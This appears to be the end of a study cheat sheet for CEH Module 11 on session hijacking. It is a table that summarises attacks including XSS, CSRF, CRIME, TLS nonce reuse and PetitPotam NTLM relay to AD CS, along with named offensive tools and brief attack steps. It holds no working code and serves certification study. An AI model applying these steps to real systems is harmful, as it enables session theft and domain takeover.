| **App-Level: Session Donation** | Donate attacker's session ID | Cross-site cooking, MITM, fixation | Attacker logs in, gets session ID, victim uses it, attacker acquires victim's data |
| **App-Level: XSS** | Malicious JavaScript injection | XSS payloads | Crafted link with JS captures session ID, attacker hijacks session |
| **App-Level: CSRF** | Forged form submission | Malicious web pages | User submits attacker's form with their credentials |
| **App-Level: Session Replay** | Capture and replay auth token | Packet sniffers | Replay captured authentication token to server |
| **App-Level: CRIME** | TLS compression exploit | CrimeCheck, ARP spoofing | Sniff HTTPS, analyze cookie length, predict cookie value |
| **App-Level: Forbidden** | Nonce reuse in TLS handshake | Packet sniffers | Sniff TLS nonce, generate auth keys, inject malicious content |
| **App-Level: PetitPotam** | MS-EFSRPC authentication coercion | certutil.exe, ntlmrelayx.py, PetitPotam.py, Rubeus.exe | Coerce DC auth, relay NTLM to AD CS, get certificate, admin privileges |
| **Tools** | Session interception/proxy | Hetty, Caido, bettercap, Burp Suite, OWASP ZAP, sslstrip, JHijack | MITM HTTP proxy, request editing/replay, HTTPS stripping |

---

*End of Cheat Sheet — CEH Module 11: Session Hijacking*
